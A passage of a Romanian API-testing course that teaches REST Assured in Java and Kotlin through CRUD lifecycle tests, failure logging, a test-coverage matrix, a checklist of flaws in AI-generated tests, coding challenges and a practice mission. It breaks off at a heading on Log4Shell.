### 6.4 Ciclul de viață complet: CRUD și curățenia de după

Acum punem totul cap la cap. Un test de CRUD verifică întreaga viață a unei resurse: o creează (`POST`), o citește (`GET`), o modifică (`PUT`), o șterge (`DELETE`) și verifică faptul că nu mai există (`404`).

![Fig. 12 — Ciclul de viață al unei postări (CRUD) și curățenia de după](/images/sessions/java-kotlin-for-testing/jk_s6/fig12_crud_lifecycle.png)

*Fig. 12 — Ciclul de viață al unei postări (CRUD) și curățenia de după:*

- **Rândul de sus:** cele cinci cereri ale ciclului, cu codurile observate live (`201`, `200`, `200`, `200`, `404`).
- **Stânga jos, `@BeforeEach`:** un utilizator nou pentru fiecare test, cu e-mail unic.
- **Dreapta jos, `@AfterEach`:** ștergerea postărilor create, apoi închiderea contului de test.
- **Mesajul de jos:** un test care lasă date în urmă strică testele colegilor de mâine.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import io.restassured.specification.RequestSpecification;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class PostLifecycleTest {

    RequestSpecification api;
    final List<Integer> createdPosts = new ArrayList<>();

    @BeforeEach
    void freshUser() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Crud",
                         "email", "qa.crud." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().statusCode(201).extract().path("data.token");
        api = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token);
    }

    @AfterEach
    void cleanUp() {
        for (int id : createdPosts) {
            int status = given().spec(api).delete("/posts/{id}", id).statusCode();
            System.out.println("  cleanup DELETE /posts/" + id + " -> " + status);
        }
        given().spec(api).post("/users/close-account").then().statusCode(200);
    }

    @Test
    void createReadUpdateDelete() {
        int id = given().spec(api).body(Map.of("body", "Draft #qualiadept"))
            .when().post("/posts")
            .then().statusCode(201).body("data.is_edited", equalTo(false))
            .extract().path("data.id");

        given().spec(api).when().get("/posts/{id}", id)
            .then().statusCode(200).body("data.body", equalTo("Draft #qualiadept"));

        given().spec(api).body(Map.of("body", "Final #qualiadept"))
            .when().put("/posts/{id}", id)
            .then().statusCode(200)
            .body("data.body", equalTo("Final #qualiadept"), "data.is_edited", equalTo(true));

        given().spec(api).when().delete("/posts/{id}", id)
            .then().statusCode(200).body("data.deleted", equalTo(true));

        given().spec(api).when().get("/posts/{id}", id)
            .then().statusCode(404).body("message", equalTo("Post not found or deleted"));
    }

    @Test
    void cannotDeleteSomeoneElsesPost() {
        int mine = given().spec(api).body(Map.of("body", "Mine"))
            .post("/posts").then().statusCode(201).extract().path("data.id");
        createdPosts.add(mine);

        given().spec(api).when().delete("/posts/{id}", 1)
            .then().statusCode(403).body("message", containsString("only delete your own posts"));
    }
}

```

```text
└─ PostLifecycleTest
  cleanup DELETE /posts/101 -> 200
   ├─ cannotDeleteSomeoneElsesPost() ✔
   ├─ createReadUpdateDelete() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import io.restassured.specification.RequestSpecification
import org.hamcrest.Matchers.equalTo

class PostLifecycleSpec : FunSpec({

    lateinit var api: RequestSpecification
    val created = mutableListOf<Int>()

    beforeTest {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Crud",
                       "email" to "qa.crud.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }
        api = Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON); auth().oauth2(token) }
    }

    afterTest {
        created.forEach { id -> println("  cleanup DELETE /posts/$id -> " + (Given { spec(api) } When { delete("/posts/{id}", id) }).statusCode()) }
        created.clear()
        Given { spec(api) } When { post("/users/close-account") } Then { statusCode(200) }
    }

    test("create, read, update, delete") {
        val id: Int = Given { spec(api); body(mapOf("body" to "Draft #qualiadept")) } When { post("/posts") } Then {
            statusCode(201)
        } Extract { path("data.id") }

        Given { spec(api) } When { get("/posts/{id}", id) } Then { statusCode(200); body("data.body", equalTo("Draft #qualiadept")) }
        Given { spec(api); body(mapOf("body" to "Final #qualiadept")) } When { put("/posts/{id}", id) } Then {
            statusCode(200); body("data.is_edited", equalTo(true))
        }
        Given { spec(api) } When { delete("/posts/{id}", id) } Then { statusCode(200) }
        Given { spec(api) } When { get("/posts/{id}", id) } Then { statusCode(404) }
    }

    test("someone else's post -> 403, mine is cleaned up afterwards") {
        created += Given { spec(api); body(mapOf("body" to "Mine")) } When { post("/posts") } Then { statusCode(201) } Extract { path<Int>("data.id") }
        Given { spec(api) } When { delete("/posts/{id}", 1) } Then {
            statusCode(403)
            body("message", equalTo("Forbidden: You can only delete your own posts"))
        }
    }
})

```

```text
└─ PostLifecycleSpec
   ├─ create, read, update, delete ✔
  cleanup DELETE /posts/102 -> 200
   ├─ someone else's post -> 403, mine is cleaned up afterwards ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

Câteva detalii care fac diferența între un test de CRUD „de curs” și unul de producție:

- **Parametrii din cale:** `delete("/posts/{id}", id)` înlocuiește `{id}` și îl codifică corect în URL. Nu construi căi prin concatenare (`"/posts/" + id`).
- **Lista `createdPosts`** ține minte tot ce a creat testul, ca `@AfterEach` să șteargă chiar și când testul pică la jumătate.
- **Testul pentru 403** încearcă să șteargă postarea cu id `1`, care aparține altui utilizator. Al doilea mesaj observat live, la editare, e la fel de clar: `Forbidden: You can only edit your own posts`.
- **Diferența dintre mesajele 404:** după ștergere, `GET` răspunde `Post not found or deleted`, iar un al doilea `DELETE` răspunde `Post not found`. Sunt mici inconsecvențe de API pe care un tester atent le notează.

### 6.5 Când un test pică: `log().ifValidationFails()`

Un test de API care pică în CI fără să arate cererea și răspunsul e frustrant. REST Assured poate afișa automat totul, dar **doar** când o verificare pică, ca log-urile să nu fie inundate când totul e verde. În exemplul de mai jos, așteptarea e greșită intenționat: trimitem un text format doar din spații și „așteptăm” `201`.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;

class LoggingDemoTest {

    @Test
    void emptyPostShowsRequestAndResponseOnFailure() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Logs",
                         "email", "qa.logs." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().extract().path("data.token");

        given().log().ifValidationFails()
            .baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token)
            .body(Map.of("body", "   "))
        .when().post("/posts")
        .then().statusCode(201);      // wrong expectation on purpose: the API answers 422
    }
}

```

```text
└─ LoggingDemoTest
Request method:	POST
Request URI:	https://apps.qualiadept.eu/hapifyme/api/v1/posts
Headers:	{Content-Type=application/json, Authorization=Bearer eyJhbGciOiJIUzI1NiJ9.u340n1.sig}
Body:		{"body":"   "}

HTTP 422
{"success":false,"status":422,"message":"Post text or image is required"}

   ├─ emptyPostShowsRequestAndResponseOnFailure() ✘ 1 expectation failed.
Expected status code <201> but was <422>.

Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

class LoggingDemoSpec : FunSpec({
    test("an empty post shows request and response on failure") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Logs",
                       "email" to "qa.logs.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        Given {
            log().ifValidationFails()
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(mapOf("body" to "   "))
        } When {
            post("/posts")
        } Then {
            statusCode(201)   // wrong expectation on purpose: the API answers 422
        }
    }
})

```

```text
└─ LoggingDemoSpec
Request method:	POST
Request URI:	https://apps.qualiadept.eu/hapifyme/api/v1/posts
Headers:	{Content-Type=application/json, Authorization=Bearer eyJhbGciOiJIUzI1NiJ9.u340n1.sig}
Body:		{"body":"   "}

HTTP 422
{"success":false,"status":422,"message":"Post text or image is required"}

   ├─ an empty post shows request and response on failure ✘ 1 expectation failed.
Expected status code <201> but was <422>.

Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

Din log vezi imediat tot ce îți trebuie pentru un raport de bug: metoda, adresa, header-ele, corpul trimis, codul primit și mesajul serverului (`Post text or image is required`). În acest caz nu e un bug, ci un test greșit: serverul a refuzat corect un text gol.

> 💡 Știai că? Log-ul afișează și header-ul `Authorization` cu token-ul. Pe un server de CI public, asta înseamnă că oricine vede log-ul poate folosi token-ul. REST Assured permite ascunderea anumitor header-e din log (`LogConfig.blacklistHeader("Authorization")`); folosește această opțiune în orice proiect real.

### 6.6 Matricea testelor pentru un endpoint

Cum știi că ai testat „suficient” un endpoint? Folosește o matrice cu categoriile de mai jos. Fiecare categorie răspunde la o altă întrebare.

![Fig. 13 — Matricea testelor pentru un endpoint: POST /posts](/images/sessions/java-kotlin-for-testing/jk_s6/fig13_test_matrix.png)

*Fig. 13 — Matricea testelor pentru un endpoint: POST /posts:*

- **Pozitiv:** funcționează cu date bune?
- **Validare și autentificare:** refuză corect datele greșite și cererile fără token?
- **Autorizare:** te oprește să modifici resursele altcuiva?
- **Contract, performanță, date:** răspunsul are forma promisă, vine la timp și testul nu lasă gunoi în urmă?
- **Ultima coloană** arată testul din această sesiune care acoperă fiecare categorie.

### 6.7 Matricea de Decizie QualiAdept

| Situație | Folosește | Evită |
|---|---|---|
| verifici 1–3 câmpuri dintr-un răspuns | `body("cale", matcher)` | să mapezi totul într-un obiect |
| lucrezi mult cu un răspuns, îl compari sau îl trimiți mai departe | record / data class + `getObject` | căi lungi repetate |
| vrei să prinzi orice schimbare de formă | JSON Schema în `src/test/resources` | aserțiuni pe fiecare câmp |
| ai nevoie de o valoare pentru pasul următor | `extract().path(...)` / `Extract { }` | să parsezi manual `asString()` |
| aceleași setări în multe teste | `RequestSpecBuilder` / `ResponseSpecBuilder` | copy-paste de `baseUri` și token |
| multe cazuri negative pe același endpoint | `@ParameterizedTest` / `withData` | o metodă de test pentru fiecare caz |
| verificări de timp | percentile pe mai multe cereri, tag separat | un prag strict pe o singură cerere |
| date de test | utilizator nou + curățenie în `@AfterEach` | conturi comune, date lăsate în urmă |

### 6.8 The Tester's Eye & AI Guardrails

Asistenții AI scriu foarte repede teste REST Assured. Le scriu și foarte des greșit, în moduri care trec de un review superficial. Iată ce să verifici în orice test de API generat:

1. **Testul verifică doar `statusCode(200)`.** Un endpoint care întoarce `200` cu corpul gol sau cu `success: false` trece. Cere cel puțin o aserțiune pe conținut.
2. **Token-ul sau parola sunt scrise direct în cod.** Mută-le în variabile de mediu înainte de commit.
3. **Testul depinde de date care există „întâmplător”** (postarea cu id `42`, utilizatorul `test@test.com`). Mâine nu mai există și testul pică. Cere date create de test.
4. **Lipsește curățenia.** Fiecare rulare lasă postări și conturi noi. Verifică existența unui `@AfterEach` / `afterTest`.
5. **Mesajele de eroare sunt inventate.** AI-ul „ghicește” texte plauzibile (`"Token is invalid"`), dar serverul spune altceva (`"Unauthorized: Invalid or expired token"`). Compară mereu cu un răspuns real.
6. **Metode REST Assured care nu există** sau care au fost scoase în 7.0. Dacă IDE-ul nu le găsește, nu le „repara” cu import-uri la întâmplare: caută-le în documentația oficială.
7. **Pragul de timp e pus „ca să treacă”** (`lessThan(60000L)`). Un prag care nu poate pica nu verifică nimic.

#### 🧪 Exercițiu de reflexie

Ia matricea din Fig. 13 și completeaz-o pentru `PUT /posts/{id}`. Ce teste ai adăuga față de `POST /posts`? (Indiciu: am observat live `403` la editarea postării altcuiva, `404` pentru un id inexistent și `422` pentru un text gol.)


---

### ⚡ Mini-Lab Cap. 6: Evaluare SLA API (evaluateSla)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch6"
  :title="jvm_s6_ch6_title"
  :description="jvm_s6_ch6_description"
  :initial-java="jvm_s6_ch6_initialJava"
  :initial-kotlin="jvm_s6_ch6_initialKotlin"
  :java-solution="jvm_s6_ch6_javaSolution"
  :kotlin-solution="jvm_s6_ch6_kotlinSolution"
  :hint="jvm_s6_ch6_hint"
  :test-cases="jvm_s6_ch6_tests"
/>

---

## **Capitolul 7: Laborator practic – provocări în Java și Kotlin 💻**

**🧠 Perspectivă**

Toate provocările de mai jos sunt și în laboratorul interactiv de pe LMS (componenta „Java vs. Kotlin”), cu aceleași ID-uri, ca să-ți poți salva progresul. Fiecare se rezolvă de două ori: o dată în Java, o dată în Kotlin. Primești codul de pornire, tabelul de teste și un indiciu. Soluțiile complete sunt în Anexă. Toate au fost rulate pe Java 21 și Kotlin 2.0.21 reale, apoi verificate cu motorul de testare al LMS-ului.

Provocările exersează logica pe care o scrii zilnic în jurul unui test de API, fără rețea: verificarea unui header de autentificare, extragerea unui câmp dintr-un răspuns JSON, verificarea unui SLA pe o listă de timpi și compararea unui cod de stare primit ca text.

Pentru fiecare provocare ai două sarcini:

1. **Implementează funcția**, până trec toate testele din tabel.
2. **Scrie suita de teste** în proiectul Maven al sesiunii: o clasă JUnit 5 în Java și un spec Kotest în Kotlin, cu un test parametrizat (`@CsvSource` / `withData`) care conține exact rândurile din tabel. Arhiva cu codul sursă al sesiunii conține deja aceste suite, ca să te poți verifica.

> 💡 Știai că? Compilatorul interactiv de pe LMS rulează în browser un subset de Java și Kotlin. De aceea funcțiile din provocări primesc și întorc doar tipuri simple (`int`, `String`, liste de numere). Codul e însă Java și Kotlin perfect valid, pe care îl poți copia direct în IntelliJ.

### Provocarea 1: Header-ul Authorization Este Corect?

**Scenariu:** Un test RestAssured primea 401 Unauthorized de la hapifyMe API, deși token-ul era valid. Cauza: header-ul era trimis ca "bearer&lt;token&gt;", fără spațiu. Scrii un helper care verifică header-ul înainte de .header("Authorization", ...).

**Dificultate:** ușor · **Concepte:** header-ul Authorization · schema Bearer · startsWith / substring / trim · Null Safety  
**Material:** Sesiunea 6 – RestAssured: autentificare și header-e

<JavaKotlinCompiler
  challenge-id="jvm-s6-c1"
  :title="jvm_s6_c1_title"
  :description="jvm_s6_c1_description"
  :initial-java="jvm_s6_c1_initialJava"
  :initial-kotlin="jvm_s6_c1_initialKotlin"
  :java-solution="jvm_s6_c1_javaSolution"
  :kotlin-solution="jvm_s6_c1_kotlinSolution"
  :hint="jvm_s6_c1_hint"
  :test-cases="jvm_s6_c1_tests"
/>

---

### Provocarea 2: Extrage un Câmp Text din Răspunsul JSON

**Scenariu:** Ca să înțelegi ce face RestAssured în spate, extragi manual email-ul din răspunsul la POST /users. Vei vedea repede de ce, în framework, lași această treabă unei biblioteci de deserializare.

**Dificultate:** avansat · **Concepte:** structura unui răspuns JSON · split și indexare · valoarea null când câmpul lipsește · de ce folosim totuși Jackson / kotlinx.serialization  
**Material:** Sesiunea 6 – Serializare și deserializare (Jackson / Gson / Kotlinx Serialization)

<JavaKotlinCompiler
  challenge-id="jvm-s6-c2"
  :title="jvm_s6_c2_title"
  :description="jvm_s6_c2_description"
  :initial-java="jvm_s6_c2_initialJava"
  :initial-kotlin="jvm_s6_c2_initialKotlin"
  :java-solution="jvm_s6_c2_javaSolution"
  :kotlin-solution="jvm_s6_c2_kotlinSolution"
  :hint="jvm_s6_c2_hint"
  :test-cases="jvm_s6_c2_tests"
/>

---

### Provocarea 3: Toate Răspunsurile Respectă SLA-ul?

**Scenariu:** Testul de performanță ușoară trimite 10 cereri GET /posts către hapifyMe API și verifică timpul fiecăreia cu time(lessThanOrEqualTo(800L)). Într-o zi, din cauza unui filtru greșit, lista de timpi a ajuns goală, iar testul a raportat „totul în SLA”.

**Dificultate:** mediu · **Concepte:** SLA pentru timpul de răspuns · adevărul vacuu pe o listă goală · bucla cu return timpuriu  
**Material:** Sesiunea 6 – Validarea timpilor de răspuns (SLA)

<JavaKotlinCompiler
  challenge-id="jvm-s6-c3"
  :title="jvm_s6_c3_title"
  :description="jvm_s6_c3_description"
  :initial-java="jvm_s6_c3_initialJava"
  :initial-kotlin="jvm_s6_c3_initialKotlin"
  :java-solution="jvm_s6_c3_javaSolution"
  :kotlin-solution="jvm_s6_c3_kotlinSolution"
  :hint="jvm_s6_c3_hint"
  :test-cases="jvm_s6_c3_tests"
/>

---

### Provocarea 4: Codul de Stare Se Potrivește cu Așteptarea?

**Scenariu:** În fișierul de date al testelor de API, unele cazuri cer exact 201 Created, iar altele acceptă orice eroare de client (4xx). În loc să scrii două tipuri de aserțiuni, faci un singur helper care înțelege ambele forme.

**Dificultate:** mediu · **Concepte:** familiile de coduri HTTP (2xx, 4xx) · statusCode(201) vs. statusCode(anyOf(...)) · comparare de String-uri · substring  
**Material:** Sesiunea 6 – Validarea codurilor de stare

<JavaKotlinCompiler
  challenge-id="jvm-s6-c4"
  :title="jvm_s6_c4_title"
  :description="jvm_s6_c4_description"
  :initial-java="jvm_s6_c4_initialJava"
  :initial-kotlin="jvm_s6_c4_initialKotlin"
  :java-solution="jvm_s6_c4_javaSolution"
  :kotlin-solution="jvm_s6_c4_kotlinSolution"
  :hint="jvm_s6_c4_hint"
  :test-cases="jvm_s6_c4_tests"
/>

---

### 7.2 Provocarea 2: Extrage un Câmp Text din Răspunsul JSON

**Dificultate:** avansat · **Concepte:** structura unui răspuns JSON, split și indexare, valoarea null când câmpul lipsește, de ce folosim totuși Jackson / kotlinx.serialization · **Pe LMS:** `jvm-s6-c2`

**Scenariu.** Ca să înțelegi ce face RestAssured în spate, extragi manual email-ul din răspunsul la POST /users. Vei vedea repede de ce, în framework, lași această treabă unei biblioteci de deserializare.

**Cerința.** Implementează extractJsonString(json, field) pentru un JSON compact (fără spații), ex.: {"id":7,"email":"ana@qualiadept.eu","role":"admin"}. Returnează valoarea text a câmpului cerut (fără ghilimele) sau null dacă câmpul text lipsește. Este exact ceea ce face jsonPath().getString("email") în RestAssured, în variantă manuală.

**Cod de pornire – Java:**

```java
public class JsonField {
    // {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; camp lipsa -> null
    public static String extractJsonString(String json, String field) {
        // TODO: construieste cheia "\"field\":\"", foloseste split si verifica lungimea rezultatului
        return null;
    }

    public static void main(String[] args) {
        String body = "{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}";
        System.out.println("email = " + extractJsonString(body, "email"));
    }
}
```

**Cod de pornire – Kotlin:**

```kotlin
// {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; camp lipsa -> null
fun extractJsonString(json: String, field: String): String? {
    // TODO: construieste cheia "\"field\":\"", foloseste split si verifica parts.size
    return null
}

fun main() {
    val body = "{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}"
    val email = extractJsonString(body, "email")
    println("email = $email")
}
```

**Testele de verificare:**

| Test | Apel | Rezultat așteptat |
|---|---|---|
| Extrage email-ul | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}", "email")` | `ana@qualiadept.eu` |
| Extrage ultimul câmp | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}", "role")` | `admin` |
| Câmp lipsă: null | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\"}", "token")` | `null` |
| Câmp numeric (nu text): null | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\"}", "id")` | `null` |
| Valoare text goală | `extractJsonString("{\"token\":\"\",\"type\":\"Bearer\"}", "token")` | „” (șir gol) |

> 💡 Indiciu. Cheia de căutat este "\"" + field + "\":\"". Împarte JSON-ul cu split(cheie): dacă rezultatul are mai puțin de 2 bucăți, câmpul lipsește (return null). Altfel valoarea este partea a doua, tăiată la prima ghilimea: parts[1].split("\"")[0]. În Java folosește var parts = ...

### 7.3 Provocarea 3: Toate Răspunsurile Respectă SLA-ul?

**Dificultate:** mediu · **Concepte:** SLA pentru timpul de răspuns, adevărul vacuu pe o listă goală, bucla cu return timpuriu · **Pe LMS:** `jvm-s6-c3`

**Scenariu.** Testul de performanță ușoară trimite 10 cereri GET /posts către hapifyMe API și verifică timpul fiecăreia cu time(lessThanOrEqualTo(800L)). Într-o zi, din cauza unui filtru greșit, lista de timpi a ajuns goală, iar testul a raportat „totul în SLA”.

**Cerința.** Implementează allWithinSla(timesMs, slaMs) care returnează true doar dacă lista NU este goală și fiecare timp de răspuns este mai mic sau egal cu slaMs. O listă goală înseamnă „nu am măsurat nimic”, deci rezultatul este false.

**Cod de pornire – Java:**

```java
import java.util.List;

public class SlaGuard {
    // true doar daca lista nu e goala si toti timpii sunt <= slaMs
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        // TODO: BUG – pentru o lista goala functia raspunde true
        return true;
    }

    public static void main(String[] args) {
        System.out.println(allWithinSla(List.of(120, 640, 800), 800));
        System.out.println(allWithinSla(List.of(), 800));
    }
}
```

**Cod de pornire – Kotlin:**

```kotlin
// true doar daca lista nu e goala si toti timpii sunt <= slaMs
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    // TODO: BUG – pentru o lista goala functia raspunde true
    return true
}

fun main() {
    println(allWithinSla(listOf(120, 640, 800), 800))
    println(allWithinSla(listOf(), 800))
}
```

**Testele de verificare:**

| Test | Apel | Rezultat așteptat |
|---|---|---|
| Toți timpii sub SLA | `allWithinSla([120, 640, 800], 800)` | `true` |
| Un singur timp peste SLA strică tot | `allWithinSla([120, 801, 300], 800)` | `false` |
| Listă goală: false (nu am măsurat nimic) | `allWithinSla([], 800)` | `false` |
| Un singur timp, exact la limită | `allWithinSla([800], 800)` | `true` |
| Ultimul timp este cel lent | `allWithinSla([10, 20, 3000], 2000)` | `false` |

> 💡 Indiciu. Tratează întâi lista goală (return false). Apoi parcurge timpii: la primul timp mai mare decât slaMs returnează false; dacă bucla se termină, returnează true.

### 7.4 Provocarea 4: Codul de Stare Se Potrivește cu Așteptarea?

**Dificultate:** mediu · **Concepte:** familiile de coduri HTTP (2xx, 4xx), statusCode(201) vs. statusCode(anyOf(...)), comparare de String-uri, substring · **Pe LMS:** `jvm-s6-c4`

**Scenariu.** În fișierul de date al testelor de API, unele cazuri cer exact 201 Created, iar altele acceptă orice eroare de client (4xx). În loc să scrii două tipuri de aserțiuni, faci un singur helper care înțelege ambele forme.

**Cerința.** Implementează statusMatches(expected, actual). expected este fie un cod exact ("201"), fie o familie ("2xx", "4xx", "5xx"). Returnează true dacă actual (int) se potrivește: pentru un cod exact, valorile trebuie să fie identice; pentru o familie, prima cifră a lui actual trebuie să fie egală cu prima cifră din expected.

**Cod de pornire – Java:**

```java
public class StatusExpectation {
    // "201" = cod exact; "2xx" / "4xx" / "5xx" = familie
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        // TODO: trateaza si familiile de forma "4xx"
        return expected.equals(actualText);
    }

    public static void main(String[] args) {
        System.out.println(statusMatches("201", 201));
        System.out.println(statusMatches("4xx", 404));
    }
}
```

**Cod de pornire – Kotlin:**

```kotlin
// "201" = cod exact; "2xx" / "4xx" / "5xx" = familie
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    // TODO: trateaza si familiile de forma "4xx"
    return expected == actualText
}

fun main() {
    println(statusMatches("201", 201))
    println(statusMatches("4xx", 404))
}
```

**Testele de verificare:**

| Test | Apel | Rezultat așteptat |
|---|---|---|
| Cod exact 201 | `statusMatches("201", 201)` | `true` |
| Cod exact greșit: 200 în loc de 201 | `statusMatches("201", 200)` | `false` |
| Familia 4xx acceptă 404 | `statusMatches("4xx", 404)` | `true` |
| Familia 4xx acceptă 422 | `statusMatches("4xx", 422)` | `true` |
| Familia 2xx respinge 500 | `statusMatches("2xx", 500)` | `false` |
| Familia 5xx acceptă 503 | `statusMatches("5xx", 503)` | `true` |

> 💡 Indiciu. Transformă actual în text cu "" + actual. Dacă expected.endsWith("xx"), compară primele caractere cu substring(0, 1); altfel compară textele întregi (equals în Java, == în Kotlin).

## **Capitolul 8: Recapitulare, concluzii și misiunea practică 🎯**

**🧠 Perspectivă**

Ai trecut de la teste care verifică funcții izolate la teste care vorbesc cu un server real, se autentifică, creează date, le verifică și fac curățenie. În Sesiunea 7 urcăm încă un nivel în piramidă, la interfața grafică, cu Page Object Model în Selenium și Playwright. Multe dintre testele de UI pe care le vei scrie își vor pregăti datele exact prin API, cu ce ai învățat azi: creezi utilizatorul și postarea prin REST Assured, apoi verifici în browser doar ce vede utilizatorul.

### 8.1 Recapitulare

| Concept | ☕ Java (REST Assured) | 🟣 Kotlin (`kotlin-extensions`) | Ideea de reținut |
|---|---|---|---|
| Structura testului | `given().when().then()` | `Given { } When { } Then { }` | cerere → acțiune → verificare |
| Cod de stare | `.statusCode(201)` | `statusCode(201)` | verifică și mesajul la erori |
| Câmp din corp | `.body("data.id", notNullValue())` | `body("data.id", notNullValue())` | căi GPath + matchere Hamcrest |
| Token | `.auth().oauth2(token)` | `auth().oauth2(token)` | `Authorization: Bearer …`, cu spațiu |
| Valoare pentru pasul următor | `.extract().path("data.token")` | `Extract { path("data.token") }` | legi cererile între ele |
| Setări comune | `RequestSpecBuilder`, `ResponseSpecBuilder` | `object HapifySpecs` | un singur loc de modificat |
| JSON → obiect | `getObject("data", Post.class)` + record | `getObject("data", Post::class.java)` + data class | `ignoreUnknown`, altfel testele pică la câmpuri noi |
| Contract | `matchesJsonSchemaInClasspath(...)` | la fel | forma întregului răspuns |
| Timp | `.time(lessThanOrEqualTo(800L))` | `time(lessThanOrEqualTo(800L))` | percentile, nu o singură cerere |
| Date de test | `@BeforeEach` + `@AfterEach` | `beforeTest { }` + `afterTest { }` | utilizator nou, curățenie garantată |
| Depanare | `log().ifValidationFails()` | la fel | ascunde `Authorization` în log-uri |

### 8.2 Concluzii

1. **Regulile de business se testează cel mai eficient la nivel API:** rapid, stabil, fără browser.
2. **`given / when / then` e același tipar** în Java și în Kotlin; doar sintaxa diferă (`when` e cuvânt rezervat în Kotlin).
3. **Testele negative contează la fel de mult ca cele pozitive.** `401` și `403` nu sunt interschimbabile.
4. **Specificațiile elimină duplicarea** și transformă o schimbare de mediu într-o modificare de un rând.
5. **Records și data classes fac testele tipizate,** dar maparea strictă pică la orice câmp nou: alege conștient între toleranță și contract.
6. **JSON Schema verifică forma** întregului răspuns și dă mesaje de eroare precise.
7. **SLA-ul se verifică pe mai multe cereri, cu percentile;** prima cerere „rece” e mai lentă.
8. **Un test de API își creează datele și face curățenie.** Altfel strică testele colegilor.

### 8.3 Misiunea practică

În proiectul `qualiadept-java-kotlin-for-testing` (arhiva sesiunii), pe hapifyMe API:

1. **Scrie `PostUpdateTest`** (Java, JUnit 5) pentru `PUT /posts/{id}` cu:
   - un test pozitiv care verifică `data.body` și `data.is_edited = true`;
   - un `@ParameterizedTest` pentru cazurile negative observate live: postarea altcuiva (`403`), id inexistent (`404`), text gol (`422`), fiecare cu mesajul exact;
   - curățenie în `@AfterEach`.
2. **Scrie `PostUpdateSpec`** (Kotlin, Kotest) cu aceleași cazuri, folosind `withData` și `HapifySpecs`.
3. **Adaugă o schemă** `schemas/me.json` pentru răspunsul de la `GET /auth/me`, cu `additionalProperties: false` pe obiectul `user`, și un test care o folosește. Verifică ce se întâmplă dacă scoți un câmp din schemă.
4. **Mută toate testele de timp** sub tag-ul `sla` și rulează-le separat: `mvn test -Dgroups=sla` pentru Java, `-Dkotest.tags=Sla` pentru Kotlin. Adaugă o cerere de încălzire în `@BeforeAll`.
5. **Bonus de securitate:** trimite la `POST /posts` un corp cu câmpuri pe care clientul nu ar trebui să le poată seta (`"likes_count": 999`, `"is_pinned": true`) și verifică în răspuns că serverul le-a ignorat. Notează rezultatul în `README.md`, ca observație de testare.

## **Capitolul Bonus: Trei incidente care au trecut prin API-uri 📚**

**🧠 Perspectivă**

Toate cele trei povești de mai jos au început cu o cerere HTTP aparent nevinovată: un header, câțiva parametri, o adresă de e-mail. Niciuna nu a fost un bug „de UI”. Toate se testează exact cu instrumentele din această sesiune: cereri construite intenționat greșit și verificări pe ce răspunde serverul.

### B.1 Log4Shell: un header care executa cod (decembrie 2021)

